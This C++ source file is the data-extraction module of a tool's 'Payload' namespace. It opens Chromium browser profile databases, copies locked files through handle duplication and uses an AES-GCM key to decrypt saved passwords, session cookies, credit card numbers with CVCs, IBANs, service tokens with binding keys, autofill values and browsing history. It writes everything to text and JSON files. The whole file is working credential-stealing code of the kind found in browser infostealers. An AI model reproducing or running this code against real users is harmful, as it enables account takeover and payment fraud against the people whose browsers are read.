// (c) 00nx (forked from @xaitax)
// Licensed under the MIT License. See LICENSE file in the project root for full license information.

#include "data_extractor.hpp"
#include "handle_duplicator.hpp"
#include "../crypto/aes_gcm.hpp"
#include <fstream>
#include <sstream>
#include <iomanip>
#include <map>

namespace Payload {

    DataExtractor::DataExtractor(PipeClient& pipe, const std::vector<uint8_t>& key, const std::filesystem::path& outputBase,
                                 bool jsonOutput, bool txtOutput)
        : m_pipe(pipe), m_key(key), m_outputBase(outputBase), m_json(jsonOutput), m_txt(txtOutput) {}

    sqlite3* DataExtractor::OpenDatabase(const std::filesystem::path& dbPath) {
        sqlite3* db = nullptr;
        std::string uri = "file:" + dbPath.string() + "?nolock=1";
        if (sqlite3_open_v2(uri.c_str(), &db, SQLITE_OPEN_READONLY | SQLITE_OPEN_URI, nullptr) != SQLITE_OK) {
            if (db) sqlite3_close(db);
            return nullptr;
        }
        return db;
    }

    sqlite3* DataExtractor::OpenDatabaseWithHandleDuplication(const std::filesystem::path& dbPath) {
        sqlite3* db = OpenDatabase(dbPath);
        if (db) {
            sqlite3_stmt* stmt = nullptr;
            if (sqlite3_prepare_v2(db, "SELECT 1", -1, &stmt, nullptr) == SQLITE_OK) {
                if (sqlite3_step(stmt) == SQLITE_ROW) {
                    sqlite3_finalize(stmt);
                    return db;
                }
                sqlite3_finalize(stmt);
            }
            sqlite3_close(db);
            db = nullptr;
        }

        HandleDuplicator duplicator;

        auto tempDir = m_outputBase / ".temp";
        auto tempDbPath = duplicator.CopyLockedFile(dbPath, tempDir);

        if (!tempDbPath) {
            return nullptr;
        }

        m_tempFiles.push_back(*tempDbPath);

        return OpenDatabase(*tempDbPath);
    }

    void DataExtractor::CleanupTempFiles() {
        for (const auto& tempFile : m_tempFiles) {
            try {
                if (std::filesystem::exists(tempFile)) {
                    std::filesystem::remove(tempFile);
                }
            } catch (...) {
                // Ignore cleanup failures
            }
        }
        m_tempFiles.clear();

        try {
            auto tempDir = m_outputBase / ".temp";
            if (std::filesystem::exists(tempDir) && std::filesystem::is_empty(tempDir)) {
                std::filesystem::remove(tempDir);
            }
        } catch (...) {}
    }

    void DataExtractor::WriteText(const std::filesystem::path& outBase, const std::vector<std::string>& entries) {
        if (!m_txt || entries.empty()) return;

        auto outFile = outBase;
        outFile.replace_extension(".txt");

        std::filesystem::create_directories(outFile.parent_path());
        std::ofstream out(outFile);

        for (const auto& e : entries)
            out << e;
    }

    void DataExtractor::WriteJson(const std::filesystem::path& outBase, const std::vector<std::string>& entries) {
        if (!m_json || entries.empty()) return;

        auto outFile = outBase;
        outFile.replace_extension(".json");

        std::filesystem::create_directories(outFile.parent_path());
        std::ofstream out(outFile);

        out << "[\n";
        for (size_t i = 0; i < entries.size(); ++i)
            out << entries[i] << (i < entries.size() - 1 ? ",\n" : "\n");
        out << "]";
    }

    void DataExtractor::ProcessProfile(const std::filesystem::path& profilePath, const std::string& browserName) {
        m_pipe.Log("PROFILE:" + profilePath.filename().string());

        auto outDir = m_outputBase / browserName / profilePath.filename();

        try {
            // Cookies
            auto cookiePath = profilePath / "Network" / "Cookies";
            if (std::filesystem::exists(cookiePath)) {
                if (auto db = OpenDatabaseWithHandleDuplication(cookiePath)) {
                    ExtractCookies(db, outDir / "cookies");
                    sqlite3_close(db);
                }
            }
        } catch(...) {}

        try {
            // Passwords (local)
            auto loginPath = profilePath / "Login Data";
            if (std::filesystem::exists(loginPath)) {
                if (auto db = OpenDatabaseWithHandleDuplication(loginPath)) {
                    ExtractPasswords(db, outDir / "passwords");
                    sqlite3_close(db);
                }
            }
        } catch(...) {}

        try {
            // Passwords (account-synced)
            auto loginAccountPath = profilePath / "Login Data For Account";
            if (std::filesystem::exists(loginAccountPath)) {
                if (auto db = OpenDatabaseWithHandleDuplication(loginAccountPath)) {
                    ExtractPasswords(db, outDir / "passwords_account");
                    sqlite3_close(db);
                }
            }
        } catch(...) {}

        try {
            // Cards, IBANs, Tokens & Autofill (Web Data)
            auto webDataPath = profilePath / "Web Data";
            if (std::filesystem::exists(webDataPath)) {
                if (auto db = OpenDatabaseWithHandleDuplication(webDataPath)) {
                    ExtractCards(db, outDir / "cards");
                    ExtractIBANs(db, outDir / "iban");
                    ExtractTokens(db, outDir / "tokens");
                    ExtractAutofill(db, outDir / "autofill");
                    sqlite3_close(db);
                }
            }
        } catch(...) {}

        try {
            // History
            auto historyPath = profilePath / "History";
            if (std::filesystem::exists(historyPath)) {
                if (auto db = OpenDatabaseWithHandleDuplication(historyPath)) {
                    ExtractHistory(db, outDir / "history");
                    sqlite3_close(db);
                }
            }
        } catch(...) {}

        CleanupTempFiles();
    }

void DataExtractor::ExtractCookies(sqlite3* db, const std::filesystem::path& outBase) {
    sqlite3_stmt* stmt;
    const char* query =
        "SELECT host_key, name, path, is_secure, is_httponly, expires_utc, encrypted_value FROM cookies";

    if (sqlite3_prepare_v2(db, query, -1, &stmt, nullptr) != SQLITE_OK) return;

    std::vector<std::string> txtEntries;
    std::vector<std::string> jsonEntries;
    int total = 0;

    while (sqlite3_step(stmt) == SQLITE_ROW) {
        total++;

        const void* blob = sqlite3_column_blob(stmt, 6);
        int blobLen = sqlite3_column_bytes(stmt, 6);

        if (blob && blobLen > 0) {
            std::vector<uint8_t> encrypted((uint8_t*)blob, (uint8_t*)blob + blobLen);
            auto decrypted = Crypto::AesGcm::Decrypt(m_key, encrypted);

            if (decrypted && !decrypted->empty()) {

                // Chrome has 32-byte header
                std::string val;
                if (decrypted->size() > 32)
                    val = std::string((char*)decrypted->data() + 32, decrypted->size() - 32);
                else
                    val = std::string((char*)decrypted->data(), decrypted->size());

                // --- HOST (KEEP DOT) ---
                const char* host_raw = (const char*)sqlite3_column_text(stmt, 0);
                std::string host = host_raw ? host_raw : "";

                // --- NAME ---
                const char* name_raw = (const char*)sqlite3_column_text(stmt, 1);
                std::string name = name_raw ? name_raw : "";

                // --- PATH ---
                const char* path_raw = (const char*)sqlite3_column_text(stmt, 2);
                std::string path = path_raw ? path_raw : "/";

                // --- HTTPS ---
                bool https = sqlite3_column_int(stmt, 3) != 0;

                // --- HTTPONLY ---
                bool http_only = sqlite3_column_int(stmt, 4) != 0;

                // --- WebKit → UNIX ---
                int64_t webkit_us = sqlite3_column_int64(stmt, 5);
                int64_t expires = (webkit_us / 1'000'000) - 11644473600LL;
                if (expires < 0) expires = 0;

                // --- Flags ---
                bool include_subdomains = (!host.empty() && host[0] == '.');
                bool secure = https;

                if (m_txt) {
                    std::ostringstream ss;
                    ss << host << "\t"
                       << (include_subdomains ? "TRUE" : "FALSE") << "\t"
                       << path << "\t"
                       << (secure ? "TRUE" : "FALSE") << "\t"
                       << expires << "\t"
                       << name << "\t"
                       << val << "\n";
                    txtEntries.push_back(ss.str());
                }

                if (m_json) {
                    std::ostringstream ss;
                    ss << "{\"host\":\"" << EscapeJson(host) << "\","
                       << "\"name\":\"" << EscapeJson(name) << "\","
                       << "\"path\":\"" << EscapeJson(path) << "\","
                       << "\"secure\":" << (secure ? "true" : "false") << ","
                       << "\"http_only\":" << (http_only ? "true" : "false") << ","
                       << "\"expires\":" << expires << ","
                       << "\"value\":\"" << EscapeJson(val) << "\"}";
                    jsonEntries.push_back(ss.str());
                }
            }
        }
    }

    sqlite3_finalize(stmt);

    if (!txtEntries.empty() || !jsonEntries.empty()) {
        WriteText(outBase, txtEntries);
        WriteJson(outBase, jsonEntries);
        m_pipe.Log("COOKIES:" + std::to_string(txtEntries.size() ? txtEntries.size() : jsonEntries.size()) + ":" + std::to_string(total));
    }
}


void DataExtractor::ExtractPasswords(sqlite3* db, const std::filesystem::path& outBase) {
    sqlite3_stmt* stmt;
    const char* query =
        "SELECT origin_url, username_value, password_value FROM logins";

    if (sqlite3_prepare_v2(db, query, -1, &stmt, nullptr) != SQLITE_OK) return;

    std::vector<std::string> txtEntries;
    std::vector<std::string> jsonEntries;

    while (sqlite3_step(stmt) == SQLITE_ROW) {
        const void* blob = sqlite3_column_blob(stmt, 2);
        int blobLen = sqlite3_column_bytes(stmt, 2);

        if (blob && blobLen > 0) {
            std::vector<uint8_t> encrypted((uint8_t*)blob, (uint8_t*)blob + blobLen);
            auto decrypted = Crypto::AesGcm::Decrypt(m_key, encrypted);

            if (decrypted && !decrypted->empty()) {
                std::string val((char*)decrypted->data(), decrypted->size());

                const char* url_raw  = (const char*)sqlite3_column_text(stmt, 0);
                const char* user_raw = (const char*)sqlite3_column_text(stmt, 1);

                std::string url  = url_raw  ? url_raw  : "";
                std::string user = user_raw ? user_raw : "";

                if (m_txt) {
                    std::stringstream ss;
                    ss << "url: " << url << "\n"
                       << "username: " << user << "\n"
                       << "password: " << val << "\n"
                       << "\n----------------------------------------------------------------------------------------------------\n";
                    txtEntries.push_back(ss.str());
                }

                if (m_json) {
                    std::stringstream ss;
                    ss << "{\"url\":\"" << EscapeJson(url) << "\","
                       << "\"username\":\"" << EscapeJson(user) << "\","
                       << "\"password\":\"" << EscapeJson(val) << "\"}";
                    jsonEntries.push_back(ss.str());
                }
            }
        }
    }

    sqlite3_finalize(stmt);

    if (!txtEntries.empty() || !jsonEntries.empty()) {
        WriteText(outBase, txtEntries);
        WriteJson(outBase, jsonEntries);
        m_pipe.Log("PASSWORDS:" + std::to_string(txtEntries.size() ? txtEntries.size() : jsonEntries.size()));
    }
}

    void DataExtractor::ExtractCards(sqlite3* db, const std::filesystem::path& outBase) {
        // 1. Load CVCs
        std::map<std::string, std::string> cvcMap;
        sqlite3_stmt* stmt;
        if (sqlite3_prepare_v2(db, "SELECT guid, value_encrypted FROM local_stored_cvc", -1, &stmt, nullptr) == SQLITE_OK) {
            while (sqlite3_step(stmt) == SQLITE_ROW) {
                const char* guid = (const char*)sqlite3_column_text(stmt, 0);
                const void* blob = sqlite3_column_blob(stmt, 1);
                int len = sqlite3_column_bytes(stmt, 1);
                if (guid && blob && len > 0) {
                    std::vector<uint8_t> enc((uint8_t*)blob, (uint8_t*)blob + len);
                    auto dec = Crypto::AesGcm::Decrypt(m_key, enc);
                    if (dec) cvcMap[guid] = std::string((char*)dec->data(), dec->size());
                }
            }
            sqlite3_finalize(stmt);
        }

        // 2. Extract Cards
        if (sqlite3_prepare_v2(db, "SELECT guid, name_on_card, expiration_month, expiration_year, card_number_encrypted FROM credit_cards", -1, &stmt, nullptr) != SQLITE_OK) return;

        std::vector<std::string> txtEntries;
        std::vector<std::string> jsonEntries;
        while (sqlite3_step(stmt) == SQLITE_ROW) {
            const char* guid = (const char*)sqlite3_column_text(stmt, 0);
            const void* blob = sqlite3_column_blob(stmt, 4);
            int len = sqlite3_column_bytes(stmt, 4);

            if (blob && len > 0) {
                std::vector<uint8_t> enc((uint8_t*)blob, (uint8_t*)blob + len);
                auto dec = Crypto::AesGcm::Decrypt(m_key, enc);
                if (dec) {
                    std::string num((char*)dec->data(), dec->size());
                    std::string cvc = (guid && cvcMap.count(guid)) ? cvcMap[guid] : "";
                    const char* nameRaw = (const char*)sqlite3_column_text(stmt, 1);

                    if (m_txt) {
                        std::stringstream ss;
                        ss << "name: " << (nameRaw ? nameRaw : "") << "\n"
                           << "expires: " << sqlite3_column_int(stmt, 2) << "/" << sqlite3_column_int(stmt, 3) << "\n"
                           << "number: " << num << "\n"
                           << "cvc: " << cvc << "\n"
                           << "\n----------------------------------------------------------------------------------------------------\n";
                        txtEntries.push_back(ss.str());
                    }

                    if (m_json) {
                        std::stringstream ss;
                        ss << "{\"name\":\"" << EscapeJson(nameRaw ? nameRaw : "") << "\","
                           << "\"month\":" << sqlite3_column_int(stmt, 2) << ","
                           << "\"year\":" << sqlite3_column_int(stmt, 3) << ","
                           << "\"number\":\"" << EscapeJson(num) << "\","
                           << "\"cvc\":\"" << EscapeJson(cvc) << "\"}";
                        jsonEntries.push_back(ss.str());
                    }
                }
            }
        }
        sqlite3_finalize(stmt);

        if (!txtEntries.empty() || !jsonEntries.empty()) {
            WriteText(outBase, txtEntries);
            WriteJson(outBase, jsonEntries);
            m_pipe.Log("CARDS:" + std::to_string(txtEntries.size() ? txtEntries.size() : jsonEntries.size()));
        }
    }

    void DataExtractor::ExtractIBANs(sqlite3* db, const std::filesystem::path& outBase) {
        sqlite3_stmt* stmt;
        if (sqlite3_prepare_v2(db, "SELECT value_encrypted, nickname FROM local_ibans", -1, &stmt, nullptr) != SQLITE_OK) return;

        std::vector<std::string> txtEntries;
        std::vector<std::string> jsonEntries;
        while (sqlite3_step(stmt) == SQLITE_ROW) {
            const void* blob = sqlite3_column_blob(stmt, 0);
            int len = sqlite3_column_bytes(stmt, 0);

            if (blob && len > 0) {
                std::vector<uint8_t> enc((uint8_t*)blob, (uint8_t*)blob + len);
                auto dec = Crypto::AesGcm::Decrypt(m_key, enc);
                if (dec) {
                    std::string val((char*)dec->data(), dec->size());
                    const char* nicknameRaw = (const char*)sqlite3_column_text(stmt, 1);

                    if (m_txt) {
                        std::stringstream ss;
                        ss << "nickname: " << (nicknameRaw ? nicknameRaw : "") << "\n"
                           << "iban: " << val << "\n"
                           << "\n----------------------------------------------------------------------------------------------------\n";
                        txtEntries.push_back(ss.str());
                    }

                    if (m_json) {
                        std::stringstream ss;
                        ss << "{\"nickname\":\"" << EscapeJson(nicknameRaw ? nicknameRaw : "") << "\","
                           << "\"iban\":\"" << EscapeJson(val) << "\"}";
                        jsonEntries.push_back(ss.str());
                    }
                }
            }
        }
        sqlite3_finalize(stmt);

        if (!txtEntries.empty() || !jsonEntries.empty()) {
            WriteText(outBase, txtEntries);
            WriteJson(outBase, jsonEntries);
            m_pipe.Log("IBANS:" + std::to_string(txtEntries.size() ? txtEntries.size() : jsonEntries.size()));
        }
    }

    void DataExtractor::ExtractTokens(sqlite3* db, const std::filesystem::path& outBase) {
        sqlite3_stmt* stmt;
        bool hasBindingKey = true;

        if (sqlite3_prepare_v2(db, "SELECT service, encrypted_token, binding_key FROM token_service", -1, &stmt, nullptr) != SQLITE_OK) {
            hasBindingKey = false;
            if (sqlite3_prepare_v2(db, "SELECT service, encrypted_token FROM token_service", -1, &stmt, nullptr) != SQLITE_OK) return;
        }

        std::vector<std::string> txtEntries;
        std::vector<std::string> jsonEntries;
        while (sqlite3_step(stmt) == SQLITE_ROW) {
            const void* blob = sqlite3_column_blob(stmt, 1);
            int len = sqlite3_column_bytes(stmt, 1);

            if (blob && len > 0) {
                std::vector<uint8_t> enc((uint8_t*)blob, (uint8_t*)blob + len);
                auto dec = Crypto::AesGcm::Decrypt(m_key, enc);
                if (dec) {
                    std::string val((char*)dec->data(), dec->size());
                    std::string bindingKey = "";

                    if (hasBindingKey) {
                        const void* bKeyBlob = sqlite3_column_blob(stmt, 2);
                        int bKeyLen = sqlite3_column_bytes(stmt, 2);
                        if (bKeyBlob && bKeyLen > 0) {
                            std::vector<uint8_t> encKey((uint8_t*)bKeyBlob, (uint8_t*)bKeyBlob + bKeyLen);
                            auto decKey = Crypto::AesGcm::Decrypt(m_key, encKey);
                            if (decKey) {
                                bindingKey = std::string((char*)decKey->data(), decKey->size());
                            }
                        }
                    }

                    const char* serviceRaw = (const char*)sqlite3_column_text(stmt, 0);

                    if (m_txt) {
                        std::stringstream ss;
                        ss << "service: " << (serviceRaw ? serviceRaw : "") << "\n"
                           << "token: " << val << "\n"
                           << "binding_key: " << bindingKey << "\n"
                           << "\n----------------------------------------------------------------------------------------------------\n";
                        txtEntries.push_back(ss.str());
                    }

                    if (m_json) {
                        std::stringstream ss;
                        ss << "{\"service\":\"" << EscapeJson(serviceRaw ? serviceRaw : "") << "\","
                           << "\"token\":\"" << EscapeJson(val) << "\","
                           << "\"binding_key\":\"" << EscapeJson(bindingKey) << "\"}";
                        jsonEntries.push_back(ss.str());
                    }
                }
            }
        }
        sqlite3_finalize(stmt);

        if (!txtEntries.empty() || !jsonEntries.empty()) {
            WriteText(outBase, txtEntries);
            WriteJson(outBase, jsonEntries);
            m_pipe.Log("TOKENS:" + std::to_string(txtEntries.size() ? txtEntries.size() : jsonEntries.size()));
        }
    }

    void DataExtractor::ExtractAutofill(sqlite3* db, const std::filesystem::path& outBase) {
        bool hasEncrypted = false;
        {
            sqlite3_stmt* stmt = nullptr;
            if (sqlite3_prepare_v2(db, "SELECT COUNT(*) FROM pragma_table_info('autofill') WHERE name='value_encrypted'", -1, &stmt, nullptr) == SQLITE_OK) {
                if (sqlite3_step(stmt) == SQLITE_ROW) {
                    hasEncrypted = sqlite3_column_int(stmt, 0) > 0;
                }
                sqlite3_finalize(stmt);
            }
        }

        const char* query = hasEncrypted
            ? "SELECT name, value, value_encrypted, count FROM autofill"
            : "SELECT name, value, count FROM autofill";

        sqlite3_stmt* stmt;
        if (sqlite3_prepare_v2(db, query, -1, &stmt, nullptr) != SQLITE_OK) return;

        std::vector<std::string> txtEntries;
        std::vector<std::string> jsonEntries;
        while (sqlite3_step(stmt) == SQLITE_ROW) {
            const char* nameRaw = (const char*)sqlite3_column_text(stmt, 0);
            std::string name = nameRaw ? nameRaw : "";

            std::string value;
            const char* plainRaw = (const char*)sqlite3_column_text(stmt, 1);
            if (plainRaw && plainRaw[0] != '\0') {
                value = plainRaw;
            } else if (hasEncrypted) {
                const void* blob = sqlite3_column_blob(stmt, 2);
                int len = sqlite3_column_bytes(stmt, 2);
                if (blob && len > 0) {
                    std::vector<uint8_t> enc((uint8_t*)blob, (uint8_t*)blob + len);
                    auto dec = Crypto::AesGcm::Decrypt(m_key, enc);
                    if (dec && !dec->empty()) {
                        value = std::string((char*)dec->data(), dec->size());
                    }
                }
            }

            if (value.empty()) continue;

            int count = sqlite3_column_int(stmt, hasEncrypted ? 3 : 2);

            if (m_txt) {
                std::stringstream ss;
                ss << "name: " << name << "\n"
                   << "value: " << value << "\n"
                   << "count: " << count << "\n"
                   << "\n----------------------------------------------------------------------------------------------------\n";
                txtEntries.push_back(ss.str());
            }

            if (m_json) {
                std::stringstream ss;
                ss << "{\"name\":\"" << EscapeJson(name) << "\","
                   << "\"value\":\"" << EscapeJson(value) << "\","
                   << "\"count\":" << count << "}";
                jsonEntries.push_back(ss.str());
            }
        }
        sqlite3_finalize(stmt);

        if (!txtEntries.empty() || !jsonEntries.empty()) {
            WriteText(outBase, txtEntries);
            WriteJson(outBase, jsonEntries);
            m_pipe.Log("AUTOFILL:" + std::to_string(txtEntries.size() ? txtEntries.size() : jsonEntries.size()));
        }
    }

    void DataExtractor::ExtractHistory(sqlite3* db, const std::filesystem::path& outBase) {
        sqlite3_stmt* stmt;
        const char* query = "SELECT url, title, visit_count, last_visit_time FROM urls ORDER BY last_visit_time DESC";

        if (sqlite3_prepare_v2(db, query, -1, &stmt, nullptr) != SQLITE_OK) return;

        std::vector<std::string> txtEntries;
        std::vector<std::string> jsonEntries;
        while (sqlite3_step(stmt) == SQLITE_ROW) {
            const char* urlRaw = (const char*)sqlite3_column_text(stmt, 0);
            const char* titleRaw = (const char*)sqlite3_column_text(stmt, 1);

            std::string url = urlRaw ? urlRaw : "";
            std::string title = titleRaw ? titleRaw : "";
            if (url.empty()) continue;

            int visits = sqlite3_column_int(stmt, 2);

            int64_t webkit_us = sqlite3_column_int64(stmt, 3);
            int64_t lastVisit = (webkit_us / 1'000'000) - 11644473600LL;
            if (lastVisit < 0) lastVisit = 0;

            if (m_txt) {
                std::stringstream ss;
                ss << "url: " << url << "\n"
                   << "title: " << title << "\n"
                   << "visits: " << visits << "\n"
                   << "last_visit: " << lastVisit << "\n"
                   << "\n----------------------------------------------------------------------------------------------------\n";
                txtEntries.push_back(ss.str());
            }

            if (m_json) {
                std::stringstream ss;
                ss << "{\"url\":\"" << EscapeJson(url) << "\","
                   << "\"title\":\"" << EscapeJson(title) << "\","
                   << "\"visit_count\":" << visits << ","
                   << "\"last_visit\":" << lastVisit << "}";
                jsonEntries.push_back(ss.str());
            }
        }
        sqlite3_finalize(stmt);

        if (!txtEntries.empty() || !jsonEntries.empty()) {
            WriteText(outBase, txtEntries);
            WriteJson(outBase, jsonEntries);
            m_pipe.Log("HISTORY:" + std::to_string(txtEntries.size() ? txtEntries.size() : jsonEntries.size()));
        }
    }

    std::string DataExtractor::EscapeJson(const std::string& s) {
        std::ostringstream o;
        for (char c : s) {
            if (c == '"') o << "\\\"";
            else if (c == '\\') o << "\\\\";
            else if (c == '\b') o << "\\b";
            else if (c == '\f') o << "\\f";
            else if (c == '\n') o << "\\n";
            else if (c == '\r') o << "\\r";
            else if (c == '\t') o << "\\t";
            else if ('\x00' <= c && c <= '\x1f') o << "\\u" << std::hex << std::setw(4) << std::setfill('0') << (int)c;
            else o << c;
        }
        return o.str();
    }

}
